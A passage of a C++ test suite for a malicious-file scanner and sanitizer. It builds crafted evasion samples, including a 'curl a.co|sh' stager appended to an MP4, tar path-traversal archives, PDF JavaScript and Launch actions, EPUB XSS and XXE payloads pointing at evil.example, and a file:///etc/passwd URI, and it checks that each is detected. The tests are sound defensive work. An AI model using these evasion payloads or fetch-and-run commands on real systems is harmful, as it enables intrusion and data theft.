    std::string r2 = scan_file(p).to_json().dump(2);
    CHECK_EQ(r1, r2);
}

void test_cli_exit_codes() {
    TempEnv env;
    std::string clean = env.write_str("ok.txt", "just text\n");
    ByteVec elf = {0x7F, 'E', 'L', 'F'};
    elf.insert(elf.end(), 32, 0);
    std::string evil = env.write_file("fake.pdf", elf);

    QuietStdout q;
    CHECK_EQ(run_cli({"--no-color", clean}), 0);
    CHECK_EQ(run_cli({"--no-color", evil}), 2);
    CHECK_EQ(run_cli({"--no-color", "/nonexistent/path/xyz"}), 3);
}

void test_rules_toml_rejects_unknown_field() {
    bool threw = false;
    try {
        (void)parse_rules_toml("schema_version = 1\nunknown_key = true\n");
    } catch (const std::exception&) {
        threw = true;
    }
    CHECK(threw);
}

void test_zip64_integer_overflow_does_not_crash() {
    // Craft a ZIP with ZIP64 local_header_offset = UINT64_MAX - 10 to ensure no OOB read
    ZipWriter zw;
    zw.add_entry("a.txt", "hello");
    ByteVec z = zw.finish_to_buffer();

    // Corrupt CD entry local_header_offset to 0xFFFFFFFF and append a ZIP64 extra field with UINT64_MAX - 10
    static const uint8_t kCdSig[4] = {0x50, 0x4B, 0x01, 0x02};
    static const uint8_t kEocdSig[4] = {0x50, 0x4B, 0x05, 0x06};
    size_t cd_pos = find_bytes(z.data(), z.size(), kCdSig, 4);
    size_t eocd_pos = rfind_bytes(z.data(), z.size(), kEocdSig, 4);
    CHECK(cd_pos != std::string::npos && eocd_pos != std::string::npos);

    // Patch CD local_header_offset = 0xFFFFFFFF and extra_len = 12
    z[cd_pos + 30] = 12;
    z[cd_pos + 31] = 0;
    z[cd_pos + 42] = 0xFF;
    z[cd_pos + 43] = 0xFF;
    z[cd_pos + 44] = 0xFF;
    z[cd_pos + 45] = 0xFF;

    ByteVec z64_extra;
    write_le16(z64_extra, 0x0001); // ZIP64 extra header ID
    write_le16(z64_extra, 8);      // 8 bytes for local_header_offset
    uint64_t bad_off = UINT64_MAX - 10ULL;
    write_le32(z64_extra, static_cast<uint32_t>(bad_off & 0xFFFFFFFFULL));
    write_le32(z64_extra, static_cast<uint32_t>(bad_off >> 32));

    z.insert(z.begin() + static_cast<std::ptrdiff_t>(eocd_pos), z64_extra.begin(), z64_extra.end());
    size_t new_eocd = eocd_pos + z64_extra.size();
    uint32_t new_cd_size = read_le32(z.data() + new_eocd + 12) + static_cast<uint32_t>(z64_extra.size());
    z[new_eocd + 12] = static_cast<uint8_t>(new_cd_size & 0xFF);
    z[new_eocd + 13] = static_cast<uint8_t>((new_cd_size >> 8) & 0xFF);
    z[new_eocd + 14] = static_cast<uint8_t>((new_cd_size >> 16) & 0xFF);
    z[new_eocd + 15] = static_cast<uint8_t>((new_cd_size >> 24) & 0xFF);

    auto zf = ZipArchive::open_buffer(z);
    CHECK(zf.has_value());
    auto rr = zf->read_entry(0);
    CHECK_EQ(rr.status, ZipReadStatus::Corrupt);
}

void test_tar_pax_underflow_and_corrupt_trailer_does_not_mask_danger() {
    TempEnv env;
    // 1. PAX record with rec_len=1 (smaller than header prefix) must not underflow/crash
    ByteVec tar;
    append_tar_entry(tar, "PaxHeaders/x", 'x', ascii_to_bytes("1 path=foo\n"));
    append_tar_entry(tar, "../../evil_slip.txt", '0', ascii_to_bytes("payload"));
    // Append corrupted trailing header (non-zero, invalid checksum) instead of zero blocks
    ByteVec garbage(512, 0x41);
    tar.insert(tar.end(), garbage.begin(), garbage.end());

    std::string p = env.write_file("corrupt_evil.tar.gz", gzip_compress_bytes(tar));
    auto r = scan_file(p);
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("TAR_CORRUPT") == 1);
    CHECK(codes.count("TAR_SLIP_PATH_TRAVERSAL") == 1);
}

void test_concatenated_gzip_tar_detected() {
    TempEnv env;
    ByteVec tar1;
    append_tar_entry(tar1, "good.txt", '0', ascii_to_bytes("benign\n"));
    ByteVec tar2;
    append_tar_entry(tar2, "../../sneaky.txt", '0', ascii_to_bytes("evil\n"));
    finish_tar(tar2);

    ByteVec gz1 = gzip_compress_bytes(tar1);
    ByteVec gz2 = gzip_compress_bytes(tar2);
    gz1.insert(gz1.end(), gz2.begin(), gz2.end());

    auto r = scan_file(env.write_file("concat.tar.gz", gz1));
    CHECK_EQ(r.verdict, Verdict::RED);
    CHECK(finding_codes(r).count("TAR_SLIP_PATH_TRAVERSAL") == 1);
}

void test_single_compressed_gz_executable_detected() {
    TempEnv env;
    ByteVec elf = {0x7F, 'E', 'L', 'F'};
    elf.insert(elf.end(), 64, 0);
    auto r = scan_file(env.write_file("hidden.gz", gzip_compress_bytes(elf)));
    CHECK_EQ(r.verdict, Verdict::RED);
    CHECK(finding_codes(r).count("COMPRESSED_EXECUTABLE") == 1);
}

void test_pdf_hardening_evasions_and_huge_objnum() {
    TempEnv env;
    // 1. Leading data before %PDF-, %endobj comment evasion, trailer /Encrypt, huge obj number, fake trailing %%EOF
    std::string pdf =
        "JUNK_PREFIX_123456\n"
        "%PDF-1.7\n"
        "999999999999999999999 0 obj\n<< /Info (ignored) >>\nendobj\n"
        "1 0 obj\n"
        "<< /Title (endobj test stream) %endobj\n"
        "/OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n"
        "endobj\n"
        "trailer << /Encrypt 5 0 R /Root 1 0 R >>\n"
        "%%EOF\n"
        "#!/bin/sh\necho hidden\n"
        "%%EOF\n";

    auto r = scan_file(env.write_str("tricky.pdf", pdf));
    CHECK_EQ(r.detected_type, std::string("PDF"));
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("PDF_LEADING_DATA") == 1);
    CHECK(codes.count("PDF_JAVASCRIPT") == 1);
    CHECK(codes.count("PDF_ENCRYPTED") == 1);
    CHECK(codes.count("PDF_TRAILING_EXEC") == 1);
}

void test_png_and_jpeg_fake_eof_evasion_and_metadata_exec() {
    TempEnv env;
    // PNG with trailing shell script followed by a FAKE IEND chunk at EOF
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    ByteVec fake_tail = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec fake_iend = {0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    ByteVec evil_png = png;
    evil_png.insert(evil_png.end(), fake_tail.begin(), fake_tail.end());
    evil_png.insert(evil_png.end(), fake_iend.begin(), fake_iend.end());

    std::string p_png = env.write_file("fake_iend.png", evil_png);
    auto r_png = scan_file(p_png);
    CHECK_EQ(r_png.verdict, Verdict::RED);
    CHECK(finding_codes(r_png).count("PNG_TRAILING_EXEC") == 1);

    // Sanitizing strips everything after the FIRST real IEND
    auto s_png = sanitize_file(p_png);
    CHECK(s_png.success);
    CHECK_EQ(s_png.after_report->verdict, Verdict::GREEN);
    CHECK(read_file_bytes(*s_png.output_path) == png);

    // JPEG with trailing shell script followed by a FAKE FFD9
    ByteVec jpg = {0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x04, 'J', 'F', 0xFF, 0xD9};
    ByteVec evil_jpg = jpg;
    evil_jpg.insert(evil_jpg.end(), fake_tail.begin(), fake_tail.end());
    evil_jpg.push_back(0xFF);
    evil_jpg.push_back(0xD9);

    auto r_jpg = scan_file(env.write_file("fake_eoi.jpg", evil_jpg));
    CHECK_EQ(r_jpg.verdict, Verdict::RED);
    CHECK(finding_codes(r_jpg).count("JPEG_TRAILING_EXEC") == 1);

    // PNG with script inside tEXt chunk
    ByteVec text_payload = ascii_to_bytes("Comment\0<script>alert(1)</script>");
    // Build with explicit size because of embedded NUL
    const char raw_txt[] = "Comment\0<script>alert(1)</script>";
    ByteVec png_text = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'};
    uint32_t tlen = static_cast<uint32_t>(sizeof(raw_txt) - 1);
    png_text.push_back(static_cast<uint8_t>((tlen >> 24) & 0xFF));
    png_text.push_back(static_cast<uint8_t>((tlen >> 16) & 0xFF));
    png_text.push_back(static_cast<uint8_t>((tlen >> 8) & 0xFF));
    png_text.push_back(static_cast<uint8_t>(tlen & 0xFF));
    png_text.insert(png_text.end(), {'t', 'E', 'X', 't'});
    png_text.insert(png_text.end(), reinterpret_cast<const uint8_t*>(raw_txt),
                    reinterpret_cast<const uint8_t*>(raw_txt) + tlen);
    png_text.insert(png_text.end(), {0, 0, 0, 0}); // dummy CRC
    png_text.insert(png_text.end(), fake_iend.begin(), fake_iend.end());

    auto r_txt = scan_file(env.write_file("meta_script.png", png_text));
    CHECK_EQ(r_txt.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_txt).count("PNG_METADATA_SCRIPT") == 1);
}

void test_mp4_overflow_and_small_tail_exec() {
    TempEnv env;
    // Valid ftyp box + short (<64B) shell stager appended at end
    ByteVec mp4 = {0, 0, 0, 12, 'f', 't', 'y', 'p', 'i', 's', 'o', 'm'};
    ByteVec stager = ascii_to_bytes("#!/bin/sh\ncurl a.co|sh\n"); // 23 bytes (< 64B tolerance)
    mp4.insert(mp4.end(), stager.begin(), stager.end());

    auto r1 = scan_file(env.write_file("stager.mp4", mp4));
    CHECK_EQ(r1.verdict, Verdict::RED);
    CHECK(finding_codes(r1).count("MP4_TRAILING_EXEC") == 1);

    // 64-bit box_size overflow check
    ByteVec ov = {0, 0, 0, 12, 'f', 't', 'y', 'p', 'i', 's', 'o', 'm',
                  0, 0, 0, 1, 'f', 'r', 'e', 'e',
                  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xF8};
    auto r2 = scan_file(env.write_file("overflow.mp4", ov));
    CHECK_EQ(r2.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r2).count("MP4_MALFORMED_BOX") == 1);
}

void test_symlink_loop_protection_in_collect_targets() {
    TempEnv env;
    fs::path sub = env.root / "dirA";
    fs::create_directories(sub);
    write_file_bytes((sub / "a.txt").string(), ascii_to_bytes("ok\n"));
    std::error_code ec;
    fs::create_directory_symlink(env.root, sub / "loop_back", ec);
    CHECK(!ec);

    auto [files, errors] = collect_targets({env.root.string()}, true, false);
    CHECK(errors.empty());
    CHECK_EQ(files.size(), size_t(1));
}

void test_standalone_svg_and_nested_pdf_in_zip_and_schemas_domain() {
    TempEnv env;
    // Standalone SVG with <script> must be RED
    auto r_svg = scan_file(env.write_str("pic.svg", R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>)"));
    CHECK_EQ(r_svg.verdict, Verdict::RED);
    CHECK(finding_codes(r_svg).count("MARKUP_SCRIPT_TAG") == 1);

    // Malicious PDF nested inside a plain ZIP must be RED
    std::string evil_pdf = "%PDF-1.4\n1 0 obj\n<</OpenAction <</S /Launch /F (cmd.exe)>>>>\nendobj\n%%EOF\n";
    ZipWriter zw;
    zw.add_entry("report.pdf", evil_pdf);
    std::string zp = (env.root / "bundle.zip").string();
    zw.finish_to_file(zp);
    auto r_zip = scan_file(zp);
    CHECK_EQ(r_zip.verdict, Verdict::RED);
    CHECK(finding_codes(r_zip).count("PDF_LAUNCH") == 1);

    // EPUB with http://schemas.evil.com/steal must NOT be whitelisted as standard namespace
    ZipWriter ez;
    ez.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    ez.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    ez.add_entry("OEBPS/ch1.xhtml",
                 R"(<html xmlns="http://www.w3.org/1999/xhtml"><body><a href="http://schemas.evil.com/leak">x</a></body></html>)");
    std::string ep = (env.root / "schemas_bypass.epub").string();
    ez.finish_to_file(ep);
    auto r_ep = scan_file(ep);
    CHECK_EQ(r_ep.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_ep).count("EPUB_EXTERNAL_URLS") == 1);
}

void test_epub_sanitizer_resists_regex_bypasses() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml",
                 R"(<?xml version="1.0"?><!DOCTYPE foo SYSTEM "http://evil.example/xxe.dtd"><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><body>)HTML"
                 R"HTML(<scr<script></script>ipt>alert(1)</script>)HTML"
                 R"HTML(<svg:script>alert(2)</svg:script>)HTML"
                 R"HTML(<img src="x"onerror="alert(3)"/>)HTML"
                 R"HTML(<div onanimationstart="alert(4)">hi</div>)HTML"
                 R"HTML(<a href="data:text/html,&lt;script&gt;alert(5)&lt;/script&gt;">link</a>)HTML"
                 R"HTML(<a href="&#x6a;avascript:alert(6)">ent</a>)HTML"
                 R"HTML(<script>unclosed_payload)HTML");
    std::string ep = (env.root / "bypass.epub").string();
    zw.finish_to_file(ep);

    CHECK_EQ(scan_file(ep).verdict, Verdict::RED);
    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
}

void test_util_hardening_limits_and_portability() {
    // 1. Portable SHA-256 test vector ("abc")
    std::string h = sha256_hex_bytes(reinterpret_cast<const uint8_t*>("abc"), 3);
    CHECK_EQ(h, std::string("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"));

    // 2. format_with_commas(INT64_MIN) has no UB
    CHECK_EQ(format_with_commas(INT64_MIN), std::string("-9,223,372,036,854,775,808"));

    // 3. ANSI terminal escape sanitization
    CHECK_EQ(sanitize_terminal_string("bad\x1b[32m[GREEN ]\x1b[0m.pdf"), std::string("bad[GREEN ].pdf"));

    // 4. JSON deep nesting rejected
    std::string deep_json(300, '[');
    deep_json.append(300, ']');
    bool json_threw = false;
    try {
        (void)JsonValue::parse(deep_json);
    } catch (const std::exception&) {
        json_threw = true;
    }
    CHECK(json_threw);

    // 5. JSON unpaired surrogate preserves following escape cleanly
    JsonValue sv = JsonValue::parse(R"("\uD800\u0041")");
    CHECK_EQ(sv.as_string(), std::string("\xEF\xBF\xBD" "A"));

    // 6. TOML deep nesting rejected
    std::string deep_toml = "a = " + std::string(100, '[') + std::string(100, ']') + "\n";
    bool toml_threw = false;
    try {
        (void)TomlValue::parse(deep_toml);
    } catch (const std::exception&) {
        toml_threw = true;
    }
    CHECK(toml_threw);

    // 7. VT 404 negative cache TTL expires after 1 hour while 200 stays cached for 7 days
    TempEnv env;
    double t0 = 1765460000.0;
    vt_cache_put("hash404", 404, JsonValue(nullptr), t0);
    vt_cache_put("hash200", 200, JsonValue::object(), t0);
    CHECK(vt_cache_get("hash404", kDefaultCacheTtlSeconds, t0 + 1800.0).has_value());
    CHECK(!vt_cache_get("hash404", kDefaultCacheTtlSeconds, t0 + 4000.0).has_value());
    CHECK(vt_cache_get("hash200", kDefaultCacheTtlSeconds, t0 + 4000.0).has_value());

    // 8. UTF-16 LE text is not misidentified as MP3
    ByteVec utf16 = {0xFF, 0xFE, 'H', 0x00, 'i', 0x00, '\n', 0x00};
    CHECK_EQ(detect_magic(utf16), std::string("TEXT"));
}

void test_pdf_slash_endobj_missing_endobj_and_ascii85() {
    TempEnv env;
    // 1. /endobj and /stream as PDF names must NOT truncate the object or hide /JavaScript
    std::string pdf1 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /endobj 1 /stream 2 /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"
        "trailer << /ID [(>>)] /Encrypt 9 0 R >>\n"
        "%%EOF\n";
    auto r1 = scan_file(env.write_str("name_evasion.pdf", pdf1));
    CHECK_EQ(r1.verdict, Verdict::RED);
    auto c1 = finding_codes(r1);
    CHECK(c1.count("PDF_JAVASCRIPT") == 1);
    CHECK(c1.count("PDF_ENCRYPTED") == 1);

    // 2. Object missing 'endobj' before %%EOF must still be parsed
    std::string pdf2 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /OpenAction << /S /Launch /F (sh) >> >>\n"
        "%%EOF\n";
    auto r2 = scan_file(env.write_str("missing_endobj.pdf", pdf2));
    CHECK_EQ(r2.verdict, Verdict::RED);
    CHECK(finding_codes(r2).count("PDF_LAUNCH") == 1);

    // 3. ASCII85Decode stream containing "eval(1)" -> ASCII85 of "eval(1)" is "ARoLp+<V:" -> let's encode cleanly:
    // "eval" = 0x65 0x76 0x61 0x6C = 1702257004 -> base85: 32,49,60,72,29 -> 'A','R','o','i','>' (wait, check: 32*85^4+49*85^3+60*85^2+72*85+29 = 1670420000+30092125+433500+6120+29 = 1700951774)
    // Encode "eval(x)" programmatically in test:
    auto ascii85_encode = [](std::string_view in) {
        std::string out;
        for (size_t i = 0; i < in.size(); i += 4) {
            uint32_t v = 0;
            size_t cnt = std::min<size_t>(4, in.size() - i);
            for (size_t k = 0; k < 4; ++k) {
                v = (v << 8) | (k < cnt ? static_cast<uint8_t>(in[i + k]) : 0u);
            }
            char digits[5];
            for (int k = 4; k >= 0; --k) {
                digits[k] = static_cast<char>('!' + (v % 85));
                v /= 85;
            }
            out.append(digits, cnt + 1);
        }
        out.append("~>");
        return out;
    };
    std::string a85 = ascii85_encode("#!/bin/sh\neval(1)\n");
    std::string pdf3 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Filter /ASCII85Decode /Length " + std::to_string(a85.size()) + " >>\n"
        "stream\n" + a85 + "\nendstream\nendobj\n%%EOF\n";
    auto r3 = scan_file(env.write_str("a85.pdf", pdf3));
    CHECK_EQ(r3.verdict, Verdict::RED);
    auto c3 = finding_codes(r3);
    CHECK(c3.count("PDF_EMBEDDED_EXEC_IN_STREAM") == 1);
    CHECK(c3.count("PDF_SUSPICIOUS_SCRIPT_IN_STREAM") == 1);
}

void test_zip_nul_byte_duplicate_and_lfh_mismatch() {
    TempEnv env;
    // 1. NUL byte in filename + duplicate filename
    ZipWriter zw;
    std::string nul_name = std::string("evil.command") + '\0' + ".txt";
    zw.add_entry(nul_name, "echo hi");
    zw.add_entry("dup.txt", "one");
    zw.add_entry("dup.txt", "two");
    std::string p1 = (env.root / "nul_dup.zip").string();
    zw.finish_to_file(p1);
    auto r1 = scan_file(p1);
    CHECK_EQ(r1.verdict, Verdict::RED);
    auto c1 = finding_codes(r1);
    CHECK(c1.count("ZIP_NUL_BYTE_FILENAME") == 1);
    CHECK(c1.count("ZIP_DUPLICATE_ENTRY") == 1);
    CHECK(c1.count("ZIP_EXECUTABLE_ENTRY") == 1);

    // 2. LFH vs CD filename mismatch
    ZipWriter zw2;
    zw2.add_entry("safe.txt", "hello");
    ByteVec zb = zw2.finish_to_buffer();
    // Local file header filename starts at offset 30 ("safe.txt"); change 's' -> 'x' in LFH only
    CHECK_EQ(zb[30], static_cast<uint8_t>('s'));
    zb[30] = 'x';
    auto r2 = scan_file(env.write_file("lfh_mismatch.zip", zb));
    CHECK_EQ(r2.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r2).count("ZIP_HEADER_MISMATCH") == 1);
}

void test_tar_pax_global_and_gzip_32k_boundary() {
    TempEnv env;
    // 1. PAX global extended header ('g') setting path=../../global_evil.txt
    ByteVec tar_g;
    std::string rec = "25 path=../../global_evil\n";
    rec = std::to_string(rec.size()) + " path=../../global_evil\n";
    // Compute exact PAX record length: len(" path=../../global_evil\n") = 24; with 2-digit prefix -> 26
    std::string payload_str = "26 path=../../global_evil\n";
    append_tar_entry(tar_g, "pax_global_header", 'g', ascii_to_bytes(payload_str));
    append_tar_entry(tar_g, "benign.txt", '0', ascii_to_bytes("data"));
    finish_tar(tar_g);
    auto rg = scan_file(env.write_file("pax_global.tar", tar_g));
    CHECK_EQ(rg.verdict, Verdict::RED);
    CHECK(finding_codes(rg).count("TAR_SLIP_PATH_TRAVERSAL") == 1);

    // 2. Concatenated gzip split across the 32,768-byte buffer boundary (1 byte 0x1F at offset 32767)
    // Pad member 1 compressed stream by putting incompressible random-ish data so gz1.size() == 32767
    ByteVec tar2;
    append_tar_entry(tar2, "../../after_32k.txt", '0', ascii_to_bytes("boom\n"));
    finish_tar(tar2);
    ByteVec gz2 = gzip_compress_bytes(tar2);

    // Build member 1 tar with ~32 KiB pseudo-random bytes, then adjust size until gz1.size() == 32767
    ByteVec tar1;
    ByteVec noise(40000);
    uint32_t rng = 0x12345678u;
    for (size_t i = 0; i < noise.size(); ++i) {
        rng = rng * 1664525u + 1013904223u;
        noise[i] = static_cast<uint8_t>(rng >> 24);
    }
    append_tar_entry(tar1, "blob.dat", '0', noise);
    ByteVec gz1 = gzip_compress_bytes(tar1);
    // Force exact boundary: pad gz1 with a gzip FEXTRA field or simply use a small gzip member?
    // Even simpler: prepend a valid gzip member whose compressed length is adjusted via FCOMMENT so gz1.size() == 32767!
    ByteVec tiny_tar;
    append_tar_entry(tiny_tar, "ok.txt", '0', ascii_to_bytes("hi"));
    ByteVec base_gz = gzip_compress_bytes(tiny_tar);
    // base_gz has 10-byte header with FLG=0 at offset 3. Set FEXTRA (bit 2 = 0x04) and insert XLEN + zeros
    // so total size of member 1 is exactly 32,767 bytes -> byte 32,767 is gz2[0] (0x1F), byte 32,768 is gz2[1] (0x8B)!
    CHECK(base_gz.size() < 32765);
    uint16_t extra_len = static_cast<uint16_t>(32767 - base_gz.size() - 2);
    ByteVec crafted_gz1;
    crafted_gz1.insert(crafted_gz1.end(), base_gz.begin(), base_gz.begin() + 10);
    crafted_gz1[3] |= 0x04; // FEXTRA
    write_le16(crafted_gz1, extra_len);
    crafted_gz1.insert(crafted_gz1.end(), extra_len, 0);
    crafted_gz1.insert(crafted_gz1.end(), base_gz.begin() + 10, base_gz.end());
    CHECK_EQ(crafted_gz1.size(), size_t(32767));

    crafted_gz1.insert(crafted_gz1.end(), gz2.begin(), gz2.end());
    auto rb = scan_file(env.write_file("split32k.tar.gz", crafted_gz1));
    CHECK_EQ(rb.verdict, Verdict::RED);
    CHECK(finding_codes(rb).count("TAR_SLIP_PATH_TRAVERSAL") == 1);
}

void test_epub_sanitizer_deep_nesting_xml_stylesheet_and_entity_url() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<?xml version="1.0"?>)HTML"
                 R"HTML(<?xml-stylesheet type="text/xsl" href="http://evil.example/x.xsl"?>)HTML"
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><body>)HTML"
                 R"HTML(<scr<scr<scr<scr<script></script>ipt>ipt>ipt>ipt>alert(1)</script>)HTML"
                 R"HTML(<img src="&#x68;ttps://tracker.evil/px.gif"/>)HTML"
                 R"HTML(<style>@import url(http://evil.example/a.css)</style>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string ep = (env.root / "deep_bypass.epub").string();
    zw.finish_to_file(ep);

    auto before = scan_file(ep);
    CHECK_EQ(before.verdict, Verdict::RED);
    CHECK(finding_codes(before).count("EPUB_XML_STYLESHEET") == 1);

    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
}

void test_root_symlink_app_bundle_and_invalid_timeout() {
    TempEnv env;
    // 1. Explicit root symlink directory (like /tmp -> /private/tmp on macOS) MUST be scanned
    fs::path real_dir = env.root / "real_downloads";
    fs::path app_macos = real_dir / "Trojan.app" / "Contents" / "MacOS";
    fs::create_directories(app_macos);
    write_file_bytes((real_dir / "hello.txt").string(), ascii_to_bytes("hello\n"));
    ByteVec macho = {0xCF, 0xFA, 0xED, 0xFE};
    macho.insert(macho.end(), 32, 0);
    write_file_bytes((app_macos / "Trojan").string(), macho);

    fs::path link_root = env.root / "downloads_link";
    std::error_code ec;
    fs::create_directory_symlink(real_dir, link_root, ec);
    CHECK(!ec);

    // Non-recursive scan of root symlink MUST find both hello.txt and Trojan.app/Contents/MacOS/Trojan
    auto [files, errors] = collect_targets({link_root.string()}, false, false);
    CHECK(errors.empty());
    CHECK_EQ(files.size(), size_t(2));

    // 2. CLI rejects NaN, Inf, and negative --timeout cleanly with exit code 3
    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--timeout", "nan", (real_dir / "hello.txt").string()}), 3);
        CHECK_EQ(run_cli({"--no-color", "--timeout", "inf", (real_dir / "hello.txt").string()}), 3);
        CHECK_EQ(run_cli({"--no-color", "--timeout", "-5", (real_dir / "hello.txt").string()}), 3);
    }
}

void test_png_compressed_itxt_and_mkv_attachments_and_mp3_no_dup() {
    TempEnv env;
    // 1. PNG compressed iTXt chunk containing <script>
    ByteVec zdata = zlib_compress_bytes("<script>alert(1)</script>");
    ByteVec itxt;
    const char hdr_itxt[] = "Desc\0\x01\x00\0\0"; // keyword\0 comp_flag=1 comp_method=0 lang\0 trans\0
    itxt.insert(itxt.end(), reinterpret_cast<const uint8_t*>(hdr_itxt),
                reinterpret_cast<const uint8_t*>(hdr_itxt) + sizeof(hdr_itxt) - 1);
    itxt.insert(itxt.end(), zdata.begin(), zdata.end());

    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'};
    uint32_t ilen = static_cast<uint32_t>(itxt.size());
    png.push_back(static_cast<uint8_t>((ilen >> 24) & 0xFF));
    png.push_back(static_cast<uint8_t>((ilen >> 16) & 0xFF));
    png.push_back(static_cast<uint8_t>((ilen >> 8) & 0xFF));
    png.push_back(static_cast<uint8_t>(ilen & 0xFF));
    png.insert(png.end(), {'i', 'T', 'X', 't'});
    png.insert(png.end(), itxt.begin(), itxt.end());
    png.insert(png.end(), {0, 0, 0, 0}); // dummy CRC
    png.insert(png.end(), {0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82});

    auto r_png = scan_file(env.write_file("itxt.png", png));
    CHECK_EQ(r_png.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_png).count("PNG_METADATA_SCRIPT") == 1);

    // 2. MKV with embedded executable inside Attachments (0x1941A469)
    ByteVec att_payload = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec mkv = {0x1A, 0x45, 0xDF, 0xA3, 0x88,
                   0x42, 0x82, 0x84, 'w', 'e', 'b', 'm', 0x00,
                   0x18, 0x53, 0x80, 0x67,
                   static_cast<uint8_t>(0x80 | (5 + att_payload.size())),
                   0x19, 0x41, 0xA4, 0x69,
                   static_cast<uint8_t>(0x80 | att_payload.size())};
    mkv.insert(mkv.end(), att_payload.begin(), att_payload.end());
    auto r_mkv = scan_file(env.write_file("att.mkv", mkv));
    CHECK_EQ(r_mkv.verdict, Verdict::RED);
    CHECK(finding_codes(r_mkv).count("MKV_ATTACHMENT_EXEC") == 1);

    // 3. Small MP3 with exec in ID3v2 should NOT duplicate into MP3_TRAILING_EXEC
    ByteVec id3_body = ascii_to_bytes("#!/bin/sh\necho hi\n");
    ByteVec mp3 = {'I', 'D', '3', 3, 0, 0, 0, 0, 0, static_cast<uint8_t>(id3_body.size())};
    mp3.insert(mp3.end(), id3_body.begin(), id3_body.end());
    mp3.insert(mp3.end(), 32, 0);
    auto r_mp3 = scan_file(env.write_file("small.mp3", mp3));
    auto c_mp3 = finding_codes(r_mp3);
    CHECK(c_mp3.count("MP3_ID3_EMBEDDED_EXEC") == 1);
    CHECK(c_mp3.count("MP3_TRAILING_EXEC") == 0);
}

void test_pdf_comment_obj_evasion_chained_filters_and_octal_uri() {
    TempEnv env;
    // 1. Comment containing fake huge "99999999999999 0 obj" MUST NOT hide /JavaScript inside obj 1
    std::string pdf1 =
        "%PDF-1.7\n"
        "1 0 obj\n"
        "<< % 99999999999999 0 obj\n"
        "/Author (nested 77 0 obj string)\n"
        "/OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n"
        "endobj\n%%EOF\n";
    auto r1 = scan_file(env.write_str("comment_obj_bypass.pdf", pdf1));
    CHECK_EQ(r1.verdict, Verdict::RED);
    CHECK(finding_codes(r1).count("PDF_JAVASCRIPT") == 1);

    // 2. Chained filters [/ASCII85Decode /FlateDecode] hiding shell script + eval()
    ByteVec flate = zlib_compress_bytes("#!/bin/sh\neval(1)\n");
    std::string a85;
    for (size_t i = 0; i < flate.size(); i += 4) {
        uint32_t v = 0;
        size_t cnt = std::min<size_t>(4, flate.size() - i);
        for (size_t k = 0; k < 4; ++k) {
            v = (v << 8) | (k < cnt ? flate[i + k] : 0u);
        }
        char digits[5];
        for (int k = 4; k >= 0; --k) {
            digits[k] = static_cast<char>('!' + (v % 85));
            v /= 85;
        }
        a85.append(digits, cnt + 1);
    }
    a85.append("~>");
    std::string pdf2 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Filter [/ASCII85Decode /FlateDecode] /Length " + std::to_string(a85.size()) + " >>\n"
        "stream\n" + a85 + "\nendstream\nendobj\n%%EOF\n";
    auto r2 = scan_file(env.write_str("chained_filter.pdf", pdf2));
    CHECK_EQ(r2.verdict, Verdict::RED);
    auto c2 = finding_codes(r2);
    CHECK(c2.count("PDF_EMBEDDED_EXEC_IN_STREAM") == 1);
    CHECK(c2.count("PDF_SUSPICIOUS_SCRIPT_IN_STREAM") == 1);

    // 3. Octal escape \152avascript: in /URI and odd-length hex URI
    std::string pdf3 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /S /URI /URI (\\152avascript:alert(1)) >>\nendobj\n"
        "2 0 obj\n<< /S /URI /URI <66696c653a2f2f2f6574632f7061737377643> >>\nendobj\n"
        "%%EOF\n";
    auto r3 = scan_file(env.write_str("octal_uri.pdf", pdf3));
    CHECK_EQ(r3.verdict, Verdict::YELLOW);
    auto c3 = finding_codes(r3);
    CHECK(c3.count("PDF_JS_URI_LINKS") == 1);
